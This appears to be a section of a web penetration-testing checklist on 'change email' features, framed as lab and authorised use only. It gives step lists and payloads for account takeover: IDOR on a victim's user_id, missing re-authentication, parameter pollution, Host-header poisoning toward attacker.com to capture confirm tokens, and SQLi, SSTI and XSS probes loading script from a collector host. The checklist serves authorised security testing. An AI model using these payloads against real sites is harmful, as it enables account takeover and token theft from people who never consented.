<!-- status: done -->
## WEB-FXN-07 · Change email {#web-fxn-07}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-IAM-01](#web-iam-01) · **🔧 Payload bank** [→25](#web-hunt-25) · [→57](#web-hunt-57) · **Checks** 11 (6×P1, 3×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Identity · email change — the hinge of ATO chains, comprehensive and step-by-step. Benign proof only, on two accounts you control. Tooling: Burp (Proxy/Repeater), two inboxes.

### Checks (priority order)

#### 🔴 **P1** No re-auth / no re-verify
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the change-email form may not demand the current password or verify the new address before trusting it.

1. In Repeater, submit the change-email request with NO current_password field; confirm it succeeds.
2. Immediately trigger a password reset — does it go to the NEW address before that address is verified?
3. Note whether the change takes effect instantly (authoritative) vs pending-confirmation.

~~~~text
PAYLOAD: POST /account/email {"email":"attacker@x.com"} (no current_password, no verify step)
~~~~

**Confirm:** the email changes with no re-auth and the new address is trusted immediately.  
**Escalate:** email-change → reset → 0-click ATO.

#### 🔴 **P1** Change-email IDOR
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the request carries a user/account id.

1. Capture your own change-email request; in Repeater swap the user_id/id to the victim's.
2. Set the email to one you control; forward and look for 200.
3. Trigger a reset to that address to complete the takeover.

~~~~text
PAYLOAD: POST /account/email {"user_id":<VICTIM>,"email":"attacker@x.com"}
~~~~

**Confirm:** you set the victim's email via your session.  
**Escalate:** direct ATO.

#### 🔴 **P1** Parameter pollution / confirm bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the change needs a confirmation step keyed on the email.

1. Duplicate the email param so validator and logic may read different copies.
2. Send array/object forms; try splitting which address gets the confirm (old vs new).
3. Race the confirm step (parallel requests) to land the change without the old owner acting.

~~~~text
PAYLOAD: email=you@x.com&email=victim@x.com · email[]=you@x.com&email[]=victim@x.com
~~~~

**Confirm:** pollution/race completes the change silently.  
**Escalate:** silent takeover.

#### 🔴 **P1** Pre-ATO: change to victim then claim
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** uniqueness is loose (no normalization) or verification is weak.

1. Change your email to the victim's exact address, or a normalized variant (case/dot/+tag).
2. Trigger a merge/reset flow and see whether you capture the victim's identity.

~~~~text
PAYLOAD: set email=Victim@x.com (case/dot/+tag variant) → reset
~~~~

**Confirm:** you bind to the victim's identity.  
**Escalate:** pre-ATO.

#### 🟠 **P2** Verification sent to old vs new address
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an email change triggers a confirmation mail.

1. Change the email and watch which inbox receives the confirmation — OLD (good) or NEW (weak).
2. Check whether the OLD address gets any notice at all.

~~~~text
PAYLOAD: observe which address receives the confirm / notice
~~~~

**Confirm:** confirmation goes only to the new address, bypassing the old owner.  
**Escalate:** silent takeover / lockout.

#### 🟠 **P2** Host-header poison on the confirm link
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the confirm link is built from the inbound Host.

1. In Repeater, send the change-email request with Host/X-Forwarded-Host: attacker.com.
2. Read the delivered link; if it points at your host, the victim's click leaks the confirm token.

~~~~text
PAYLOAD: Host: attacker.com · X-Forwarded-Host: attacker.com
~~~~

**Confirm:** the confirm link uses the attacker host.  
**Escalate:** token capture → ATO.

#### 🟠 **P2** Sessions survive email change
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an email change should re-establish trust / drop other sessions.

1. Keep a session in a second browser; change the email in the first.
2. Replay an authed request in the second browser — does it still work?

~~~~text
PAYLOAD: replay a pre-change session cookie
~~~~

**Confirm:** a pre-change session still authenticates.  
**Escalate:** attacker persistence.

#### 🟡 **P3** Injection / XSS in the email field
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the email flows into a query, template, or a UI/admin view.

1. Put SQLi/NoSQLi in the email field; watch for errors or a ~5s delay.
2. Where the new email renders (profile, admin user list, confirm email), plant an XSS/SSTI probe.

~~~~text
PAYLOAD: email=x' OR SLEEP(5)-- - · email="><script src=//YOUR-COLLECTOR></script> · email={{7*7}}@x.com
~~~~

**Confirm:** injection fires or the probe executes/renders.  
**Escalate:** SQLi / XSS / SSTI.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** Email change → forgot-password → ATO · H1 #1089467 (New Relic, $2,048, 214 votes)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the email field changes without re-auth/confirmation, and reset keys off the new email.

1. Change the (victim's) account email to one you control via the weak endpoint.
2. Trigger forgot-password → the reset link arrives in your inbox.
3. Set a new password → full takeover.

**Confirm:** you reset the password of an account you didn't own.  
**Impact:** ATO.

#### 🔴 **P1** IDOR on email update (userId unchanged) → mass ATO without interaction · H1 #1687415 & #969223 (DoD) · #1250037 (Stripe, $3,000)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the update request carries a userId/id the server trusts.

1. In your own change-email request, swap userId to the victim's; set the email to yours.
2. Forward → the victim's email is now attacker-controlled.
3. Scripted across IDs, this is mass ATO.

~~~~text
PAYLOAD: Email=victim@x.com&...&userId=<VICTIM_ID>&passChange=true
~~~~

**Confirm:** another account's email changes via your session.  
**Impact:** IDOR → mass ATO.
